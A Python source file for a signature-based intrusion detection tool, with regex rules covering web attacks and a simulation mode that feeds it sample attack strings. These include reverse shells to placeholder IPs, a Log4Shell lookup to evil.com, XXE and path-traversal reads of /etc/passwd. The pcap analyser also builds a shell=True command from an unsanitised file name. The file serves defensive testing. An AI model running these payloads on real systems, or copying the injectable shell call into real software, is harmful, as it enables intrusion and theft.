#!/usr/bin/env python3
"""
Simple IDS - Signature-based Intrusion Detection System
========================================================

A lightweight intrusion detection system that detects common web attacks
including SQL injection, XSS, command injection, and path traversal.

Author: [Joshua Guda]
GitHub: [https://github.com/joshuaguda281-stack]
Created: 2024
License: MIT

Features:
- SQL injection detection (UNION, OR/AND, comments, sleep)
- XSS detection (script tags, event handlers, JavaScript URIs)
- Command injection detection (semicolon, pipe, subshell)
- Path traversal detection (Unix and Windows)
- Suspicious user-agent detection (security tools)
- File upload detection (malicious extensions)
- PCAP file analysis
- Log file analysis
- Attack simulation mode

Usage:
    python3 simple_ids.py simulate              # Run attack simulation
    python3 simple_ids.py log <logfile>         # Analyze log file
    python3 simple_ids.py pcap <pcapfile>       # Analyze pcap file
    python3 simple_ids.py report                # Generate report
"""

import re
import json
import time
from datetime import datetime
from collections import defaultdict
import sys
import os
import subprocess

class SimpleIDS:
    def __init__(self):
        self.rules = []
        self.alerts = []
        self.stats = defaultdict(int)
        self.load_rules()
    
    def load_rules(self):
        """Load all detection rules"""
        
        # ============================================================
        # SQL INJECTION RULES
        # ============================================================
        
        self.rules.append({
            'name': 'SQL Injection - UNION SELECT',
            'pattern': r'union\s+select',
            'severity': 'HIGH',
            'category': 'SQL Injection',
            'description': 'Detects UNION SELECT SQL injection attempts',
            'mitigation': 'Use parameterized queries and input validation'
        })
        
        self.rules.append({
            'name': 'SQL Injection - OR/AND Boolean',
            'pattern': r"'?\s+(or|and)\s+['\"]?\d+\s*=\s*\d+",
            'severity': 'HIGH',
            'category': 'SQL Injection',
            'description': 'Detects OR/AND based boolean SQL injection',
            'mitigation': 'Use parameterized queries and input validation'
        })
        
        self.rules.append({
            'name': 'SQL Injection - Comments',
            'pattern': r'--\s*$|/\*|\*/',
            'severity': 'MEDIUM',
            'category': 'SQL Injection',
            'description': 'Detects SQL comment injection attacks',
            'mitigation': 'Strip comment characters from input'
        })
        
        self.rules.append({
            'name': 'SQL Injection - Time Based',
            'pattern': r'sleep\s*\(\s*\d+\s*\)|benchmark\s*\(|pg_sleep\s*\(',
            'severity': 'HIGH',
            'category': 'SQL Injection',
            'description': 'Detects time-based blind SQL injection',
            'mitigation': 'Use WAF rules to block time-based payloads'
        })
        
        self.rules.append({
            'name': 'SQL Injection - Stacked Queries',
            'pattern': r';.*?(drop|delete|insert|update|create|alter)',
            'severity': 'CRITICAL',
            'category': 'SQL Injection',
            'description': 'Detects stacked query SQL injection',
            'mitigation': 'Disable stacked queries if possible'
        })
        
        # ============================================================
        # XSS (CROSS-SITE SCRIPTING) RULES
        # ============================================================
        
        self.rules.append({
            'name': 'XSS - Script Tag',
            'pattern': r'<script[^>]*>.*?</script>',
            'severity': 'HIGH',
            'category': 'XSS',
            'description': 'Detects script tag based XSS attacks',
            'mitigation': 'Encode HTML entities and use CSP headers'
        })
        
        self.rules.append({
            'name': 'XSS - Event Handler',
            'pattern': r'on\w+\s*=\s*["\'][^"\']*["\']',
            'severity': 'MEDIUM',
            'category': 'XSS',
            'description': 'Detects event handler XSS (onclick, onload, etc.)',
            'mitigation': 'Strip event handler attributes from user input'
        })
        
        self.rules.append({
            'name': 'XSS - JavaScript URI',
            'pattern': r'javascript\s*:',
            'severity': 'HIGH',
            'category': 'XSS',
            'description': 'Detects javascript: URI XSS attacks',
            'mitigation': 'Block javascript: protocol in user input'
        })
        
        self.rules.append({
            'name': 'XSS - SVG/Image',
            'pattern': r'<svg[^>]*onload=|onerror=',
            'severity': 'MEDIUM',
            'category': 'XSS',
            'description': 'Detects SVG or image based XSS',
            'mitigation': 'Validate and sanitize SVG uploads'
        })
        
        self.rules.append({
            'name': 'XSS - Data URI',
            'pattern': r'data\s*:\s*text/html',
            'severity': 'MEDIUM',
            'category': 'XSS',
            'description': 'Detects data URI XSS attacks',
            'mitigation': 'Restrict data URI usage'
        })
        
        # ============================================================
        # COMMAND INJECTION RULES
        # ============================================================
        
        self.rules.append({
            'name': 'Command Injection - Semicolon',
            'pattern': r';\s*(ls|cat|whoami|id|nc|bash|sh|curl|wget|python|perl|ruby|php|powershell)',
            'severity': 'CRITICAL',
            'category': 'Command Injection',
            'description': 'Detects semicolon based command injection',
            'mitigation': 'Use allowlists for allowed commands'
        })
        
        self.rules.append({
            'name': 'Command Injection - Pipe',
            'pattern': r'\|\s*(ls|cat|whoami|id|nc|bash|sh|curl|wget|python|perl|ruby|php|powershell)',
            'severity': 'CRITICAL',
            'category': 'Command Injection',
            'description': 'Detects pipe based command injection',
            'mitigation': 'Sanitize user input before shell execution'
        })
        
        self.rules.append({
            'name': 'Command Injection - Subshell',
            'pattern': r'\$\(.*?\)|`.*?`',
            'severity': 'CRITICAL',
            'category': 'Command Injection',
            'description': 'Detects subshell command injection',
            'mitigation': 'Avoid using shell=True in subprocess calls'
        })
        
        self.rules.append({
            'name': 'Command Injection - Redirect',
            'pattern': r'>\s*/dev/tcp/|>\s*/dev/udp/',
            'severity': 'CRITICAL',
            'category': 'Command Injection',
            'description': 'Detects reverse shell via redirect',
            'mitigation': 'Block outbound connections to suspicious ports'
        })
        
        # ============================================================
        # PATH TRAVERSAL RULES
        # ============================================================
        
        self.rules.append({
            'name': 'Path Traversal - Unix',
            'pattern': r'\.\./\.\./|\.\./\.\.\\',
            'severity': 'HIGH',
            'category': 'Path Traversal',
            'description': 'Detects Unix-style path traversal',
            'mitigation': 'Use path canonicalization and chroot jails'
        })
        
        self.rules.append({
            'name': 'Path Traversal - Windows',
            'pattern': r'\.\.\\\.\.\\|\.\.\\\.\./',
            'severity': 'HIGH',
            'category': 'Path Traversal',
            'description': 'Detects Windows-style path traversal',
            'mitigation': 'Use path canonicalization and chroot jails'
        })
        
        self.rules.append({
            'name': 'Path Traversal - Encoded',
            'pattern': r'%2e%2e%2f|%2e%2e%5c',
            'severity': 'HIGH',
            'category': 'Path Traversal',
            'description': 'Detects URL-encoded path traversal',
            'mitigation': 'Decode and validate URLs before processing'
        })
        
        # ============================================================
        # RECONNAISSANCE RULES
        # ============================================================
        
        self.rules.append({
            'name': 'Reconnaissance - Security Scanner',
            'pattern': r'(sqlmap|nmap|nikto|dirbuster|gobuster|burp|wpscan|wfuzz|hydra|nessus|openvas)',
            'severity': 'MEDIUM',
            'category': 'Reconnaissance',
            'description': 'Detects security scanner user-agents or signatures',
            'mitigation': 'Block known scanner IPs'
        })
        
        self.rules.append({
            'name': 'Reconnaissance - Directory Bruteforce',
            'pattern': r'/(admin|backup|config|wp-admin|phpmyadmin|mysql|sql|old|temp|test)/',
            'severity': 'LOW',
            'category': 'Reconnaissance',
            'description': 'Detects directory bruteforce attempts',
            'mitigation': 'Implement rate limiting'
        })
        
        # ============================================================
        # FILE UPLOAD RULES
        # ============================================================
        
        self.rules.append({
            'name': 'File Upload - Malicious Extension',
            'pattern': r'\.(php|jsp|asp|aspx|cgi|pl|py|rb|sh)(\?|$|%00)',
            'severity': 'HIGH',
            'category': 'File Upload',
            'description': 'Detects potentially malicious file uploads',
            'mitigation': 'Validate file extensions and MIME types'
        })
        
        self.rules.append({
            'name': 'File Upload - Double Extension',
            'pattern': r'\.(php|jsp|asp)\.(jpg|png|gif|txt)',
            'severity': 'HIGH',
            'category': 'File Upload',
            'description': 'Detects double extension bypass attempts',
            'mitigation': 'Validate final extension after removing all dots'
        })
        
        # ============================================================
        # LOG4J / LOG4SHELL RULES
        # ============================================================
        
        self.rules.append({
            'name': 'Log4Shell - JNDI Injection',
            'pattern': r'\$\{jndi:(ldap|rmi|dns|http)://',
            'severity': 'CRITICAL',
            'category': 'Log4Shell',
            'description': 'Detects Log4Shell JNDI injection attempts',
            'mitigation': 'Update Log4j to version 2.17.0+'
        })
        
        # ============================================================
        # XXE (XML EXTERNAL ENTITY) RULES
        # ============================================================
        
        self.rules.append({
            'name': 'XXE - External Entity',
            'pattern': r'<!ENTITY\s+\+\s+SYSTEM|<!ENTITY\s+\%\s+SYSTEM',
            'severity': 'HIGH',
            'category': 'XXE',
            'description': 'Detects XML External Entity injection',
            'mitigation': 'Disable external entity processing'
        })
        
        print(f"[+] Loaded {len(self.rules)} detection rules")
    
    def detect(self, data, source="unknown"):
        """Analyze data against all rules"""
        data_lower = data.lower()
        findings = []
        
        for rule in self.rules:
            match = re.search(rule['pattern'], data_lower, re.IGNORECASE)
            if match:
                finding = {
                    'timestamp': datetime.now().isoformat(),
                    'source': source,
                    'rule': rule['name'],
                    'severity': rule['severity'],
                    'category': rule['category'],
                    'description': rule['description'],
                    'mitigation': rule.get('mitigation', 'Review and block'),
                    'matched_pattern': match.group(),
                    'data': data[:500]  # First 500 chars
                }
                findings.append(finding)
                self.stats[rule['category']] += 1
                self.alerts.append(finding)
        
        return findings
    
    def print_alert(self, alert):
        """Print formatted alert with color coding"""
        severity_colors = {
            'LOW': '\033[92m',      # Green
            'MEDIUM': '\033[93m',   # Yellow
            'HIGH': '\033[91m',     # Red
            'CRITICAL': '\033[95m'  # Purple
        }
        
        color = severity_colors.get(alert['severity'], '\033[0m')
        reset = '\033[0m'
        
        print(f"\n{color}╔══════════════════════════════════════════════════════════════════╗{reset}")
        print(f"{color}║ 🚨 {alert['rule']:<67} ║{reset}")
        print(f"{color}╠══════════════════════════════════════════════════════════════════╣{reset}")
        print(f"{color}║ Source: {alert['source']:<64} ║{reset}")
        print(f"{color}║ Severity: {alert['severity']:<62} ║{reset}")
        print(f"{color}║ Category: {alert['category']:<62} ║{reset}")
        print(f"{color}║ Description: {alert['description'][:60]:<60} ║{reset}")
        print(f"{color}║ Matched: {alert['matched_pattern'][:60]:<60} ║{reset}")
        print(f"{color}║ → Mitigation: {alert['mitigation'][:55]:<55} ║{reset}")
        
        if len(alert['data']) > 0:
            print(f"{color}║ Data: {alert['data'][:60]:<60} ║{reset}")
        
        print(f"{color}╚══════════════════════════════════════════════════════════════════╝{reset}")
    
    def analyze_log_file(self, log_file):
        """Analyze a log file for attacks"""
        print(f"[*] Analyzing log file: {log_file}")
        
        if not os.path.exists(log_file):
            print(f"[-] File not found: {log_file}")
            return
        
        line_count = 0
        alert_count = 0
        
        with open(log_file, 'r', errors='ignore') as f:
            for line_num, line in enumerate(f):
                line_count += 1
                findings = self.detect(line, f"{os.path.basename(log_file)}:{line_num}")
                
                for finding in findings:
                    alert_count += 1
                    self.print_alert(finding)
                
                # Progress indicator for large files
                if line_count % 10000 == 0:
                    print(f"  Processed {line_count} lines...", end='\r')
        
        print(f"\n[+] Analysis complete. Processed {line_count} lines.")
        print(f"[+] Found {alert_count} alerts")
    
    def analyze_pcap(self, pcap_file):
        """Analyze pcap file using tshark"""
        print(f"[*] Analyzing pcap file: {pcap_file}")
        
        if not os.path.exists(pcap_file):
            print(f"[-] File not found: {pcap_file}")
            return
        
        # Check if tshark is installed
        try:
            subprocess.run(['tshark', '--version'], capture_output=True, check=True)
        except (subprocess.CalledProcessError, FileNotFoundError):
            print("[-] tshark not found. Install wireshark: sudo apt install wireshark")
            return
        
        alert_count = 0
        
        # Extract HTTP requests
        print("[*] Extracting HTTP requests...")
        cmd = f"tshark -r {pcap_file} -Y http.request -T fields -e http.request.uri -e http.request.method 2>/dev/null"
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        
        uri_count = 0
        for line in result.stdout.split('\n'):
            if line.strip():
                uri_count += 1
                findings = self.detect(line, f"{pcap_file}:HTTP_URI")
                for finding in findings:
                    alert_count += 1
                    self.print_alert(finding)
        
        print(f"[+] Processed {uri_count} HTTP requests")
        
        # Extract DNS queries
        print("[*] Extracting DNS queries...")
        cmd = f"tshark -r {pcap_file} -Y dns.qry.name -T fields -e dns.qry.name 2>/dev/null"
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        
        dns_count = 0
        for dns_query in result.stdout.split('\n'):
            if dns_query.strip():
                dns_count += 1
                # Check for DNS tunneling (long domain names)
                if len(dns_query) > 50:
                    finding = {
                        'timestamp': datetime.now().isoformat(),
                        'source': f"{pcap_file}:DNS",
                        'rule': 'DNS Tunneling - Long Domain',
                        'severity': 'MEDIUM',
                        'category': 'C2 Communication',
                        'description': 'Unusually long DNS query - possible data exfiltration',
                        'mitigation': 'Monitor and rate-limit DNS queries',
                        'matched_pattern': dns_query[:50],
                        'data': dns_query
                    }
                    self.alerts.append(finding)
                    alert_count += 1
                    self.print_alert(finding)
        
        print(f"[+] Processed {dns_count} DNS queries")
        print(f"[+] Found {alert_count} total alerts")
    
    def simulate_attacks(self):
        """Simulate various attacks to test detection"""
        print("\n" + "="*70)
        print("🔬 IDS ATTACK SIMULATION")
        print("="*70)
        print("Simulating attacks to test detection rules...\n")
        
        attacks = [
            # SQL Injection
            ("SQLi - UNION", "SELECT * FROM users WHERE id=1 UNION SELECT username,password FROM users"),
            ("SQLi - OR", "SELECT * FROM users WHERE username='admin' OR '1'='1'"),
            ("SQLi - Comment", "SELECT * FROM users WHERE id=1-- -"),
            ("SQLi - Sleep", "SELECT * FROM users WHERE id=1 AND SLEEP(5)"),
            ("SQLi - Stacked", "SELECT * FROM users WHERE id=1; DROP TABLE users"),
            
            # XSS
            ("XSS - Script", "<script>alert('XSS')</script>"),
            ("XSS - Image", "<img src=x onerror=alert(document.cookie)>"),
            ("XSS - SVG", "<svg onload=alert('XSS')>"),
            ("XSS - JavaScript", "javascript:alert('XSS')"),
            ("XSS - Event", "<body onload=alert('XSS')>"),
            
            # Command Injection
            ("CMD - Semicolon", "127.0.0.1; whoami"),
            ("CMD - Pipe", "127.0.0.1 | nc -e /bin/bash 192.168.1.100 4444"),
            ("CMD - Subshell", "$(cat /etc/passwd)"),
            ("CMD - Reverse Shell", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
            
            # Path Traversal
            ("Path - Unix", "../../../etc/passwd"),
            ("Path - Windows", "..\\..\\..\\windows\\win.ini"),
            ("Path - Encoded", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
            
            # Reconnaissance
            ("User-Agent - SQLMap", "User-Agent: sqlmap/1.4"),
            ("User-Agent - Nikto", "User-Agent: Nikto/2.1.6"),
            ("Dir Bruteforce", "/admin/login.php"),
            
            # File Upload
            ("File Upload - PHP", "shell.php"),
            ("File Upload - Double", "shell.php.jpg"),
            
            # Log4Shell
            ("Log4Shell", "${jndi:ldap://evil.com/a}"),
            
            # XXE
            ("XXE", "<!ENTITY xxe SYSTEM 'file:///etc/passwd'>")
        ]
        
        detected = 0
        for attack_name, attack_payload in attacks:
            findings = self.detect(attack_payload, "simulation")
            if findings:
                detected += 1
                print(f"✅ DETECTED: {attack_name}")
                for finding in findings:
                    print(f"   Rule: {finding['rule']}")
                    print(f"   Matched: {finding['matched_pattern']}")
            else:
                print(f"❌ MISSED: {attack_name}")
            time.sleep(0.2)
        
        print(f"\n{'='*70}")
        print(f"📊 SIMULATION RESULTS")
        print(f"Detected: {detected}/{len(attacks)} ({detected/len(attacks)*100:.1f}%)")
        print(f"{'='*70}")
        
        return self.generate_report()
    
    def generate_report(self):
        """Generate detection report"""
        report = {
            'timestamp': datetime.now().isoformat(),
            'total_alerts': len(self.alerts),
            'alerts_by_category': dict(self.stats),
            'alerts_by_severity': defaultdict(int),
            'alerts': self.alerts[-100:]  # Last 100 alerts
        }
        
        # Count by severity
        for alert in self.alerts:
            report['alerts_by_severity'][alert['severity']] += 1
        
        # Save report
        filename = f"ids_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w') as f:
            json.dump(report, f, indent=4, default=str)
        
        print(f"\n[+] Report saved to {filename}")
        
        # Print summary
        print("\n" + "="*70)
        print("📋 IDS SUMMARY REPORT")
        print("="*70)
        print(f"Total Alerts: {len(self.alerts)}")
        
        if report['alerts_by_severity']:
            print(f"\n⚠️  ALERTS BY SEVERITY:")
            for severity, count in sorted(report['alerts_by_severity'].items(), 
                                         key=lambda x: {'CRITICAL':4,'HIGH':3,'MEDIUM':2,'LOW':1}.get(x[0],0), reverse=True):
                print(f"   {severity}: {count}")
        
        if report['alerts_by_category']:
            print(f"\n📂 ALERTS BY CATEGORY:")
            for category, count in sorted(report['alerts_by_category'].items(), key=lambda x: x[1], reverse=True):
                print(f"   {category}: {count}")
        
        print("="*70)
        
        return report


def main():
    parser = argparse.ArgumentParser(
        description='Simple IDS - Signature-based Intrusion Detection System',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  python3 simple_ids.py simulate                    # Run attack simulation
  python3 simple_ids.py log /var/log/apache2/access.log  # Analyze log file
  python3 simple_ids.py pcap capture.pcap           # Analyze pcap file
  python3 simple_ids.py report                      # Generate report from last run
        '''
    )
    
    parser.add_argument('mode', choices=['simulate', 'log', 'pcap', 'report'],
                       help='Operation mode')
    parser.add_argument('file', nargs='?', default=None,
                       help='File to analyze (required for log/pcap modes)')
    
    args = parser.parse_args()
    
    ids = SimpleIDS()
    
    if args.mode == "simulate":
        ids.simulate_attacks()
    elif args.mode == "log":
        if not args.file:
            print("[-] Please specify a log file to analyze")
            print("    Usage: python3 simple_ids.py log /var/log/apache2/access.log")
            sys.exit(1)
        ids.analyze_log_file(args.file)
        ids.generate_report()
    elif args.mode == "pcap":
        if not args.file:
            print("[-] Please specify a pcap file to analyze")
            print("    Usage: python3 simple_ids.py pcap capture.pcap")
            sys.exit(1)
        ids.analyze_pcap(args.file)
        ids.generate_report()
    elif args.mode == "report":
        ids.generate_report()


if __name__ == "__main__":
    import argparse
    main()
